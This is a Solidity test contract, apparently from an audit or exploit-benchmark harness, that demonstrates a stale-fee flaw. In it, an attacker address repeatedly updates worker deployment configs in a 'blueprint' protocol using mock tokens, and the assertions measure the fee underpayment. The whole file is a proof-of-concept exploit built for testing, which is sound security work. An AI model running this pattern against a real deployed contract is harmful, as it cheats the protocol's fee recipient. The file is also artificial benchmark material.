// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9101_L03_r3 is ExhibitHarness {
    address constant FEE_WALLET = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);
    address constant WORKER = address(0x1234);
    uint256 constant STALE_COST = 100e18;
    uint256 constant FAIR_COST = 1000e18;
    uint256 constant NUM_UPDATES = 5;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);
        _impact("cond_admin_action", 1);

        address attacker = address(0xA11CE);
        _attacker(attacker);
        _victim(FEE_WALLET);
        _measureToken(address(mockToken));

        // Owner configures payment token with a stale update cost
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), STALE_COST);

        // Attacker acquires tokens and approves the protocol
        mockToken.mint(attacker, FAIR_COST * NUM_UPDATES);
        vm.prank(attacker);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Attacker performs repeated config updates, each paying the stale cost
        for (uint256 i = 0; i < NUM_UPDATES; i++) {
            _doUpdate(attacker, i);
        }

        uint256 feeReceived = mockToken.balanceOf(FEE_WALLET);
        uint256 attackerSpent = FAIR_COST * NUM_UPDATES - mockToken.balanceOf(attacker);
        uint256 expectedFair = FAIR_COST * NUM_UPDATES;
        uint256 underpayment = expectedFair - feeReceived;

        // The contract charged the stale configured cost, not a fresh valuation
        assertEq(feeReceived, STALE_COST * NUM_UPDATES, "fee should equal stale cost * updates");
        assertEq(attackerSpent, STALE_COST * NUM_UPDATES, "attacker paid only stale cost");
        assertLt(feeReceived, expectedFair, "underpayment: fee less than fair cost");
        assertGt(underpayment, 0, "no underpayment");

        _impact("amount", underpayment);
        _impact("broken_invariant", 1);
    }

    function _doUpdate(address attacker, uint256 i) private {
        bytes32 projectId = keccak256(abi.encodePacked("stale-fee-project", i));
        vm.prank(attacker);
        blueprint.createAgentWithToken(projectId, "proposal", WORKER, "server", address(mockToken));
        bytes32 requestID = blueprint.getLatestDeploymentRequestID(attacker);
        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfig(address(mockToken), projectId, requestID, "updated");
    }
}

